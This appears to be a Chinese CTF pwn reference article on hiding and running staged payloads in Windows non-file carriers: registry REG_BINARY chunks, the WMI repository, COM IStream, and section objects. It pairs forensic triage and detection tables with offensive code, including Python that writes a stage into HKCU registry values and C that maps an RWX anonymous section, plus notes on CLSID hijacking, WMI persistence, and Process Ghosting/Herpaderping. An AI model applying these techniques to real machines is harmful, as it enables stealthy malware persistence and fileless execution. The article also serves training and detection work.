---
title: "CTF Pwn - 注册表/WMI/COM/Section 载体"
categories: ["pwn"]
topics:
  - "载体容量与可写性对照"
  - "REG_BINARY 的 1 MB 边界"
  - "WMI 仓库与事件消费者"
  - "COM IStream 与 CLSID 覆盖"
  - "Section 对象与无文件执行"
signals:
  - "样本只写注册表不落文件，进程启动后立刻出现可执行匿名映射"
  - "reg query 能看到大块 REG_BINARY 且内容熵高"
  - "系统目录里 OBJECTS.DATA 体积异常增长"
  - "进程句柄表里出现只读 section 映射到已删除文件"
  - "HKCU\\Software\\Classes\\CLSID 下出现与 HKLM 同名的键"
  - "COM 对象加载路径指向用户可写目录"
  - "题目给出的原语只有 RegSetValueEx 或 IStream::Write"
load_when: "目标需要把 stage 存进注册表/WMI/COM/section 等非文件载体，或需要从这些载体取证时加载本文"
---

# CTF Pwn - 注册表/WMI/COM/Section 载体

> **适用版本**：Windows 10 1903–11 25H2（注册表 hive 格式 1.5/1.6）、COM/OLE 结构化存储、WMI 仓库（OBJECTS.DATA）
> **最后更新**：2026-12-14
> **覆盖**：注册表 REG_BINARY、WMI 属性、COM IStream、Section 对象四类载体的容量、写读回环与无文件执行
> **参考**：MS Learn 注册表元素大小限制、MITRE T1112、Herpaderping
> **边界**：载体的触发时机（TLS 回调、loader 通知）见 `pwn-loader-notification-tls.md`，内存内拼装与跳转见 `pwn-shellcode-staged-loader.md`，本文只讨论"字节存在哪、怎么原样读回"

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

载体题的判据只有两类：**容量够不够**与**读回来是否原样**。噪声与持久化是第二层考量。

| 看到什么 | 意味着什么 | 下一步 |
| --- | --- | --- |
| `reg query` 出现几 KB 到 1 MB 的 REG_BINARY，内容是随机字节 | stage 被切成值写在注册表里 | `reg save` 导出 hive 后用解析器按值名排序拼回 |
| 值名是 `0`、`1`、`part0` 或纯十六进制 | 序号编码，注意是否零填充（影响排序） | 按数值排序而非字典序，否则拼反 |
| `%SystemRoot%\System32\wbem\Repository\OBJECTS.DATA` 体积异常 | WMI 仓库被当存储用，常见于属性藏数据 | 用 WMI 查询枚举类实例，比对属性长度 |
| 出现 `__EventFilter` + `CommandLineEventConsumer` + `__FilterToConsumerBinding` 三件套 | WMI 事件订阅持久化，噪声极大 | 直接判定为高检测面，CTF 里多为干扰项 |
| 进程句柄表里有 `SEC_IMAGE` 类型的 section 指向已删除路径 | Process Ghosting/Herpaderping 一类无文件执行 | 看文件删除与 section 创建的时序，这是唯一稳的证据 |
| `HKCU\Software\Classes\CLSID\{...}\InprocServer32` 与 HKLM 同名 | COM 劫持（用户 hive 优先级更高） | 比对两处 CLSID，确认 HKCU 指向的 DLL 是否用户可写 |
| 样本导入 `CreateStreamOnHGlobal`/`SHCreateMemStream`/`IStream::Read` | 数据在内存流里流转，不落盘 | 断在 `IStream::Read` 上 dump 缓冲区 |
| 导入 `NtCreateSection` + `NtMapViewOfSection` 但无 `CreateFileMapping` | 走的是页文件支撑的匿名 section | 检查 section 是否带 `SEC_IMAGE`，决定要不要按 PE 解析 |

两条补充判据：其一，注册表值数量多但单个都很小，通常是"分片写在同名键的不同值里"，导出整个键比逐个读快；其二，若样本同时写了注册表和 `%TEMP%` 下的零字节文件，优先怀疑 Herpaderping——那个空文件只是为了让 section 有个句柄。

## 核心知识点

### 四类载体的容量与可见性对照

| 载体 | 容量上限 | 可写主体 | 主要痕迹 |
| --- | --- | --- | --- |
| 注册表值（REG_BINARY） | 标准格式 1 MB；最新 hive 格式受可用内存约束 | 当前用户即可写 HKCU | 值名、写入时间、hive 事务日志 |
| WMI 静态属性 | 受 provider 与序列化限制，实测通常远小于 1 MB | 需管理员或特定命名空间权限 | 仓库文件增长、WMI 审计事件 |
| COM IStream | 内存流受进程内存约束，结构化存储受文件系统约束 | 取决于流由谁创建 | 组件加载路径、CLSID 解析 |
| Section（页文件支撑） | 受提交内存与页文件大小约束 | 取决于句柄是否可继承/复制 | 句柄表、`SEC_IMAGE` 标志、映射权限 |

一句话结论：**注册表最方便但不适合大载荷，section 最适合大载荷但最容易被句柄枚举抓到，WMI 容量最小噪声最大**。

### REG_BINARY：1 MB 上限与"长值落地到文件"

微软文档给出的边界是：值名最长 16,383 字符，标准格式下值数据上限 1 MB（最新 hive 格式受可用内存约束），并明确建议**超过 2,048 字节的值应存到文件、注册表里只放路径**。这条建议本身就是检测抓手：一个几万字节的 REG_BINARY 在正常软件里非常罕见。

写入用 `RegSetValueEx`（`REG_BINARY`），读取用 `RegQueryValueEx` 两段式（先拿长度再拿数据）。工程注意点：

- 类型必须显式写成 `REG_BINARY`，写成 `REG_SZ` 会被当字符串截断在第一个 NUL。
- 值名排序要按数值，`"10"` 字典序在 `"2"` 前面。
- 64 位系统上 32 位进程访问会被重定向到 `Wow6432Node`，路径要写全。

### WMI 属性：仓库型存储与事件消费者

WMI 有两个完全不同的面：**作为数据库**（自定义类 + 静态实例，属性可以放字节数组）与**作为触发器**（`__EventFilter`/`__EventConsumer`/`__FilterToConsumerBinding` 三件套）。前者适合藏数据，后者噪声极大。

作为存储时，数据最终落到 `Repository\OBJECTS.DATA`，取证上表现为该文件体积异常增长；作为触发器时，Sysmon 会记 19/20/21 三个事件 ID，基本等于自报家门。CTF 里如果看到 WMI 只用来"存"，不要浪费时间去解事件订阅。

### COM：IStream、结构化存储与 CLSID 劫持

`IStream` 是最干净的载体抽象：`CreateStreamOnHGlobal` 拿一个内存流，`Write` 写进去，`Seek(0)` 回到头，`Read` 读出来，全程不落盘。`SHCreateMemStream` 是更轻的变体（Vista+）。

结构化存储（`IStorage`/compound file）则把多个流塞进一个文件，magic 是 `D0 CF 11 E0`，好处是"一个文件装多段载荷"且能用系统 API 直接读，坏处是这个格式本身很显眼。

CLSID 劫持是另一条线：`HKCU\Software\Classes\CLSID\{...}` 的优先级高于 HKLM，普通用户即可覆盖某个进程内组件的 `InprocServer32`，下次任何进程 CoCreate 该 CLSID 就会加载攻击者的 DLL。它属于持久化而不是载荷载体，但在"无文件"叙事里经常和载体一起出现。

### Section：SEC_IMAGE 与"文件无关的执行"

`NtCreateSection` 有两种用法决定性质：

- **页文件支撑的匿名 section**：不关联任何文件，`NtMapViewOfSection` 映射后是可读写内存，执行前仍要改权限。优点是彻底无文件。
- **`SEC_IMAGE` 映射**：内核按 PE 格式解析，直接把映像映射成可执行布局。它需要一个文件句柄，于是派生出 Process Doppelgänging（事务化文件，TxF 弃用后基本失效）、Process Herpaderping（写文件→建 section→改回原内容删除，让扫描器看到的是"干净"文件）、Process Ghosting（建 section 后删文件，映射仍然有效）。

三者的共同点：**执行靠的是 section 句柄，不是磁盘上的最终内容**。这也是检测侧唯一稳的锚点——文件内容与映像内容不一致。

### 时效性：当前版本窗口与失效分层

| 机制或结论 | 引入与生效窗口 | 当前状态 | 被谁取代或备注 |
| --- | --- | --- | --- |
| REG_BINARY 承载 ≤1 MB 载荷 | 一直可用 | 可用，但 >2 KB 的值本身就是异常信号 | 无取代，容量边界未变 |
| 用户 hive CLSID 覆盖（T1546.015） | XP 起一直可用 | 可用，普通用户权限即可 | 无取代，靠注册表审计发现 |
| WMI 事件订阅持久化 | 一直可用 | 条件可用：Sysmon 19/20/21 全量记账 | 被更隐蔽的计划任务取代 |
| WMI 仓库作为纯存储 | 一直可用 | 可用，容量需按 provider 实测 | 无取代 |
| 内存 IStream（`SHCreateMemStream`） | Vista+ | 可用 | 无取代 |
| `SEC_IMAGE` + Process Ghosting | 2021 公开，Win10/11 可复现 | 条件可用：检测侧看 image section 与删除时序 | 未封堵 |
| Process Herpaderping | 2021 公开 | 条件可用：部分构建已加强文件锁校验 | 部分缓解 |
| TxF Doppelgänging | 2017 公开 | 已封堵：TxF 弃用，Win11 上不可依赖 | 由 Ghosting/Herpaderping 取代 |
| 用户态返回地址劫持（配合载体触发） | 一直可用 | 条件可用：Win11 24H2 内核 shadow stack 与 CET 影响 ROP 路径 | 需改用 JOP/数据面 |

判定口径：2025–2026 的 Windows 上，**"无文件"已经不是免杀，而是另一种证据形态**——磁盘很干净，但句柄表、section 标志与注册表写入时间三处会互相印证。载体选择的第一原则从"藏得住"变成"读得回且不产生新句柄"。

## 攻击链与解题流程

### Step 1：枚举可写载体并算容量

**目的**：找到当前权限下能写、容量够、噪声可接受的那一个载体。

**命令**：

```powershell
reg query HKCU\Software\Classes\CLSID /s /f InprocServer32 2>$null | Select-Object -First 20
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v InstallDate
(Get-Item "$env:SystemRoot\System32\wbem\Repository\OBJECTS.DATA").Length
```

**失败分支**：`reg query` 报拒绝访问 → 说明不在管理员上下文，退回到 HKCU；`OBJECTS.DATA` 读不到 → 大概率是权限或 WMI 服务未起，改走注册表路线，不要在这上面耗时间。

### Step 2：写入分片并记录契约

**目的**：把 stage 切成带序号与校验的片段写进载体，同时留下可复算的契约。

**命令**：

```python
import winreg, zlib, struct
KEY = r"Software\\CtfStage"
k = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, KEY, 0, winreg.KEY_WRITE)
blob = open("stage.bin", "rb").read()
CH = 0x8000                                   # 32 KB 一片，远低于 1 MB 上限
total = (len(blob) + CH - 1) // CH
for i in range(total):
    part = blob[i * CH:(i + 1) * CH]
    head = struct.pack("<HHI", i, total, len(part)) + struct.pack("<I", zlib.crc32(part))
    winreg.SetValueEx(k, f"{i:04d}", 0, winreg.REG_BINARY, head + part)
print("total", total)
```

**失败分支**：`SetValueEx` 抛 `OSError 87`（参数错误）→ 通常是单片超过上限或值名非法，缩小 `CH` 后重试；若写入成功但 `reg query` 看到的是 `REG_SZ`，说明类型参数写错了，删除键重来。

### Step 3：读回并逐片校验

**目的**：证明"写进去的字节能原样读回来"，这是载体题唯一的硬指标。

**命令**：

```python
import winreg, zlib, struct
k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\\CtfStage")
i, out = 0, bytearray()
while True:
    try:
        raw, typ = winreg.QueryValueEx(k, f"{i:04d}")
    except FileNotFoundError:
        break
    idx, total, ln = struct.unpack("<HHI", raw[:8])
    crc, = struct.unpack("<I", raw[8:12])
    assert idx == i and typ == winreg.REG_BINARY
    assert zlib.crc32(raw[12:12 + ln]) == crc, f"片 {i} 校验失败"
    out += raw[12:12 + ln]
    i += 1
print("reassembled", len(out), "expect", total)
```

**失败分支**：`QueryValueEx` 返回的 `typ` 是 `REG_SZ` → 写入时类型没指定，字符串路径上 NUL 会截断；片数少于 `total` → 说明有片丢失或被安全软件删了，检查注册表事务日志与 AV 日志。

### Step 4：无文件映射与执行

**目的**：不让 stage 以文件形式落地，同时让映射页具备执行权限。

**命令**：

```c
// 最小原语：匿名页文件 section + 映射 + 写 + 改权限（不含加载器逻辑）
HANDLE sec = NULL; LARGE_INTEGER sz = { .QuadPart = stage_len };
NTSTATUS st = NtCreateSection(&sec, SECTION_ALL_ACCESS, NULL, &sz,
                              PAGE_EXECUTE_READWRITE, SEC_COMMIT, NULL);
PVOID view = NULL; SIZE_T vsz = 0;
NtMapViewOfSection(sec, GetCurrentProcess(), &view, 0, 0, NULL, &vsz,
                   ViewUnmap, 0, PAGE_EXECUTE_READWRITE);
memcpy(view, stage, stage_len);
```

**失败分支**：`NtCreateSection` 返回 `STATUS_INVALID_PARAMETER` → 多半是传了 `SEC_IMAGE` 却没有合法文件句柄；映射后执行即崩 → 检查是否忘了 `SEC_COMMIT`（`SEC_RESERVE` 映射出来是未提交页）。

### Step 5：清理与检测面核对

**目的**：知道哪些痕迹删得掉、哪些删不掉，避免"以为清干净了"。

**命令**：

```powershell
reg delete HKCU\Software\CtfStage /f
Get-Process | ForEach-Object { $_.Modules } | Where-Object { $_.FileName -eq $null }
handle.exe -p (Get-Process target).Id -a 2>$null | Select-String -Pattern 'Section'
```

**失败分支**：`reg delete` 报键不存在但 `reg query` 还能看到 → 32/64 位视图不一致，显式加 `/reg:64`；`handle.exe` 看不到 section → 需要管理员权限，或改用 ETW 的 `Microsoft-Windows-Kernel-Object` 提供者。

## 常见变体与绕过

1. **多值分片**：一个键下 N 个 `0000`–`00NN` 值，读回按数值排序。失效条件：值被 AV 按"异常 REG_BINARY"清理。
2. **单值 + 内部偏移**：一个 1 MB 值里按偏移切段，靠头部索引表定位。失效条件：单值超过 1 MB 直接写失败。
3. **REG_MULTI_SZ 编码**：把 base64 塞进多字符串数组，绕开"二进制值"启发式。失效条件：字符串长度与 NUL 处理易出错。
4. **HKCU CLSID 劫持**：覆盖 `InprocServer32` 指向用户目录 DLL。失效条件：目标进程以更高完整性级别加载，或启用了 CLSID 白名单。
5. **WMI 静态实例**：自定义类 + 字节数组属性。失效条件：命名空间权限不足，或仓库被审计。
6. **WMI 事件订阅**：三件套持久化。失效条件：Sysmon 19/20/21 与 AMSI 双重记账。
7. **内存 IStream**：`SHCreateMemStream` 全内存流转。失效条件：需要同进程内有代码执行才能读。
8. **结构化存储多流**：一个 `.dat` 里多个流，按流名取。失效条件：`D0CF11E0` magic 极易被扫描。
9. **SEC_IMAGE + Ghosting**：建 section 后删文件，映射仍有效。失效条件：EDR 挂钩 `NtCreateSection` 并比对文件内容。
10. **Herpaderping**：写完改回原内容再执行。失效条件：部分 Windows 构建加强了文件锁与写时校验。
11. **资源段/overlay 载体**：把 stage 附在合法 PE 尾部或资源里。失效条件：文件完整性校验与签名验证。

## 工具与脚本模板

1. `reg query <key> /s`：递归枚举，先看值名规律。
2. `reg save HKLM\... out.hiv`：整 hive 导出，便于离线解析。
3. `reg restore`：验证导出再导入后数据是否一致。
4. Registry Explorer / `python-registry`：解析 hive，按值名排序导出。
5. `Autoruns`：看 CLSID、WMI、服务三类自启项的实际落点。
6. `Get-CimInstance -Namespace root\subscription -ClassName __EventFilter`：查 WMI 三件套。
7. `wbemtest` / `Get-WmiObject`：直接读自定义类实例属性长度。
8. `oleviewdotnet`：枚举 COM 类、查看 `InprocServer32` 与 IStream 实现。
9. `handle.exe -a` / Process Hacker：看 section 句柄与映射类型。
10. `dumpbin /headers` + `r2 -A`：确认 `SEC_IMAGE` 映射的 PE 头是否被改写。
11. `pe-sieve` / `moneta`：扫进程内 private RX 与异常映射。
12. `fsutil file queryextents`：确认"文件被删但 section 仍映射"的时序。

```python
#!/usr/bin/env python3
# carrier_probe.py — 只读载体探针：识别 .reg 导出/复合文档/PE，并按载体上限出分片计划
# 用法: python3 carrier_probe.py export.reg [--stage 65536]
import argparse
import os
import re
import sys

MAGIC = {
    b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1": "OLE 复合文档（IStorage/IStream 载体）",
    b"MZ": "PE 映像（资源段/overlay 载体）",
    b"regf": "注册表 hive（reg save 导出）",
}


def sniff(head):
    for sig, name in MAGIC.items():
        if head.startswith(sig):
            return name
    return "未知/纯文本"


def reg_values(text):
    """从 .reg 文本里提取 hex 数据块，返回 [(值名, 字节数)]，只统计不改写。"""
    out, name = [], None
    for line in text.splitlines():
        m = re.match(r'^"([^"]+)"=hex:', line)
        if m:
            name = m.group(1)
            body = line.split("hex:", 1)[1].replace("\\", "").replace(" ", "")
            body = body.rstrip(",")
            out.append((name, len(body) // 2))
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("path")
    ap.add_argument("--stage", type=int, default=65536, help="待写入的总字节数")
    a = ap.parse_args()
    raw = open(a.path, "rb").read(0x400)
    kind = sniff(raw)
    print(f"[*] {os.path.basename(a.path)} 判定为：{kind}")

    if kind.startswith("注册表") or a.path.lower().endswith(".reg"):
        text = open(a.path, "r", encoding="utf-8", errors="replace").read()
        vals = reg_values(text)
        big = [(n, s) for n, s in vals if s > 2048]
        print(f"[*] 发现 {len(vals)} 个 hex 值，总计 {sum(s for _, s in vals)} 字节")
        print(f"[*] 超过 2048 字节（MS 建议落地到文件）的值：{len(big)} 个")
        for n, s in big[:5]:
            print(f"    - {n}: {s} 字节")

    # 按载体上限给分片计划：注册表单值 1 MB，复合文档流无硬上限，PE overlay 无上限
    limit = 1 << 20 if "注册表" in kind else 8 << 20
    need = (a.stage + limit - 1) // limit
    print(f"[*] stage={a.stage}B 单载体上限≈{limit}B → 需 {need} 段")
    for i in range(need):
        tail = min(limit, a.stage - i * limit)
        print(f"    段 {i}: {tail} 字节" + ("（接近上限，建议切小）" if tail > 0.9 * limit else ""))


if __name__ == "__main__":
    main()
```

## 易错点与验证

| 错误现象 | 根因 | 验证方法 |
| --- | --- | --- |
| `SetValueEx` 成功但读回只有前半段 | 类型写成 `REG_SZ`，遇到 0x00 截断 | 读回时打印 `typ`，必须等于 `REG_BINARY` |
| 值写进了 `Wow6432Node` 而读不到 | 32 位进程被重定向 | 显式用 `KEY_WOW64_64KEY` 或 `reg /reg:64` |
| 片名 `10` 排在 `2` 前面，拼装错位 | 字典序 vs 数值序 | 用零填充命名（`0010`）或按数值排序 |
| WMI 属性写入时报 `WBEM_E_INVALID_PARAMETER` | 属性类型不是 `uint8[]` 或超过 provider 限制 | 先 `Get-CimClass` 看属性 CIM 类型 |
| section 映射后执行立即访问违例 | 用了 `SEC_RESERVE`，页未提交 | `NtQueryVirtualMemory` 看 `State` 是否 `MEM_COMMIT` |
| Ghosting 后进程起不来 | 文件删除时机早于 section 创建 | 抓 `NtCreateSection` 与 `NtClose` 的先后顺序 |
| 扫描器看到的是干净文件，但内存里是恶意映像 | Herpaderping 的典型表现 | 比对磁盘文件哈希与映像区段哈希 |

## 进阶方向

- **载体容量建模**：把四类载体的上限、写入耗时、可见性做成一张决策表，按 stage 大小自动选载体。
- **无文件执行的检测对抗**：EDR 现在主要挂钩 `NtCreateSection`，研究"不改文件但改映射"的合法路径（如 `SEC_IMAGE_NO_EXECUTE`）是下一步。
- **COM 侧深挖**：`IStream` 之外还有 `IMoniker`、`IBindStatusCallback` 等异步绑定路径，见 `pwn-loader-notification-tls.md` 中关于加载时序的部分。
- **WMI 仓库结构**：`OBJECTS.DATA` 的页式布局与索引重建，是取证与反取证共同的难点。
- **与触发衔接**：载体解决"存与读"，触发解决"何时跑"，后者见 `pwn-loader-notification-tls.md`。
- **内核侧延伸**：`pwn-windows-kernel-token.md` 里的令牌窃取常与本节的无文件执行组合成完整链。

## 参考来源

- Microsoft Learn《Registry element size limits》：值名 16,383 字符、标准格式 1 MB、>2,048 字节建议落地到文件，<https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-element-size-limits>（访问于 2026-12-14）
- MITRE ATT&CK T1112 Modify Registry，<https://attack.mitre.org/techniques/T1112/>（访问于 2026-12-14）
- MITRE ATT&CK T1546.015 Event Triggered Execution: Component Object Model Hijacking，<https://attack.mitre.org/techniques/T1546/015/>（访问于 2026-12-14）
- MITRE ATT&CK T1546.003 Event Triggered Execution: WMI Event Subscription，<https://attack.mitre.org/techniques/T1546/003/>（访问于 2026-12-14）
- MITRE ATT&CK T1027.011 Obfuscated Files or Information: Fileless Storage，<https://attack.mitre.org/techniques/T1027/011/>（访问于 2026-12-14）
- MITRE ATT&CK T1620 Reflective Code Loading，<https://attack.mitre.org/techniques/T1620/>（访问于 2026-12-14）
- hasherezade/Herpaderping：Process Herpaderping 的 PoC 与技术说明（section 创建与文件改写时序），<https://github.com/hasherezade/herpaderping>（访问于 2026-12-14）
- Elastic Security Labs：Process Ghosting 的机制与检测思路（文件删除后 section 仍映射），<https://elastic.co/blog/process-ghosting-a-new-executable-image-tampering-attack>（访问于 2026-12-14）
